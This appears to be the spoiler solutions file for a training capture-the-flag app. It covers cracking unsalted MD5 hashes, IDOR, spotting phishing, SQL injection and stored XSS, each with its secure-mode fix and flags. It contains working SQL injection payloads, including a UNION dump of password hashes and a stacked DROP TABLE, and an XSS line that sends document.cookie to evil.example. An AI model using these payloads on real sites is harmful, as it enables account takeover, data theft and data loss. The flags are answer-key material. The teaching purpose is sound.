# Solutions (spoilers)

Try each challenge first. Hints in the app walk you most of the way there.

## Challenge 1: Leaked Password Hashes

1. Every hash is 32 hex characters (128 bits). That length points to **MD5**.
2. `jreyes` and `tnguyen` have the **same hash**. Identical hashes mean identical passwords, which means there is **no salt**.
3. Click **Run attack against all hashes**. Because the hashes are unsalted, the tool hashes each word once and checks it against every account at the same time. Results:

   | User | Password |
   |------|----------|
   | mwilson (admin) | `northwind1` |
   | jreyes | `Summer2024` |
   | tnguyen | `Summer2024` |
   | dpatel | `password1` |
   | lbrooks | `letmein` |
   | scarter | not in wordlist (strong password) |

4. Log in as `mwilson` / `northwind1`. The admin console shows the flag:

   **`NW{md5_1s_n0t_a_p4ssw0rd_h4sh}`**

**Secure mode:** the dump now holds bcrypt hashes (`$2a$10$...`). Each one has its own salt, so you can only attack one account at a time, and guesses drop from thousands per second to roughly ten in a browser. Weak passwords still fall eventually, which is why the fix also covers breached-password checks, MFA and rate limiting. Five bad logins locks sign-in for 30 seconds.

## Challenge 2: Broken Access Control (IDOR)

1. You're Sam Carter, employee **1047**. The URL is `#/idor/employees/1047` and the request log shows `GET /api/employees/1047`.
2. IDs look sequential. Change the ID to other values: in the address bar, the **Jump to ID** box, or the **API console** (`GET /api/employees/1001`).
3. ID **1001** is the IT administrator, Marcus Wilson. His private HR notes contain the flag:

   **`NW{ch4ng3d_th3_1d_g0t_th3_d4t4}`**

**Secure mode:** the API checks that the requested ID matches your session (or that you're an admin). Every other ID returns **403 Forbidden**, including IDs that don't exist, so you can't use errors to map valid accounts.

## Challenge 3: Phishing Inbox

| Email | Verdict | Key tells |
|-------|---------|-----------|
| IT Helpdesk: password expires in 2 hours | **Phishing** | Lookalike domain `northwlnd` (L for i), link text doesn't match destination (`account-verify.co`), urgency and threats, DMARC fail |
| Jenna Reyes: open enrollment | **Legit** | Real domain, auth passes, link matches, no pressure, offers a phone extension |
| Dana Whitfield (CEO): quick favor | **Phishing** | Executive on a personal Gmail, gift cards, secrecy. Auth passes because it really is Gmail |
| Tom Nguyen: Truck 14 inspection | **Legit** | Internal supervisor, expected details, normal attachment, no asks |
| Fleet Parts Direct Billing: new bank details | **Phishing** | Reply-To goes to outlook.com, SPF/DMARC fail, bank change plus "past due", .html attachment |
| Fleet Parts Direct: order shipped | **Legit** | Known vendor, auth passes, matches the Truck 14 parts order, link goes to vendor's own site |

Get all six right and the flag appears:

**`NW{h0v3r_b3f0r3_y0u_cl1ck}`**

**Secure mode:** turns on what a hardened mail system adds automatically: external sender banners, SPF/DKIM/DMARC results, lookalike-domain and Reply-To warnings, link-mismatch tags and risky attachment alerts.

## Challenge 4: SQL Injection

1. Type a single quote `'` as the username and sign in. The app shows a raw SQLite syntax error and the full query:

   ```sql
   SELECT id, username, role FROM users WHERE username = ''' AND password_hash = '...'
   ```

   Your input sits inside the quotes and breaks them, so the query is built by string concatenation.
2. Close the quote yourself, add a condition that's always true, and comment out the rest. Username:

   ```
   admin' OR 1=1 --
   ```

   (any password). The WHERE clause becomes true for every row and the app logs you in as the first one, which is the admin `mwilson`. `mwilson' --` also works.
3. The admin panel shows the flag:

   **`NW{0r_1_3qu4l5_1_f0r3v3r}`**

**Extra credit (parts search):** the search query returns 3 columns, so a UNION with 3 columns pulls data from another table:

```
' UNION SELECT username, password_hash, role FROM users --
```

You can also stack a second statement, like `x'; DROP TABLE parts; --`, and the parts table really is gone. Use **Reset database** to rebuild it.

**Secure mode:** both queries use parameterized statements (`?` placeholders). Your input is sent as a bound value, so the quote is just a character and every payload fails. Raw database errors are hidden.

## Challenge 5: Stored Cross-Site Scripting

1. Post `<b>hello</b>`. It shows up bold, so the board inserts posts as raw HTML.
2. Post a payload that reads the cookie and reports it:

   ```html
   <img src=x onerror="alert(document.cookie)">
   ```

   or

   ```html
   <script>fetch("https://evil.example/?c=" + document.cookie)</script>
   ```

3. Your own view only leaks Sam's cookie (self-XSS). Click **Have Marcus open the board**. The payload runs in the admin's session, and the attacker log shows his cookie:

   **`NW{c00k13_m0nst3r_xss}`**

**Secure mode:** posts are HTML-escaped before they're inserted, and the page sends a Content Security Policy that only allows scripts with a random nonce. The payload shows up as plain text and nothing runs.
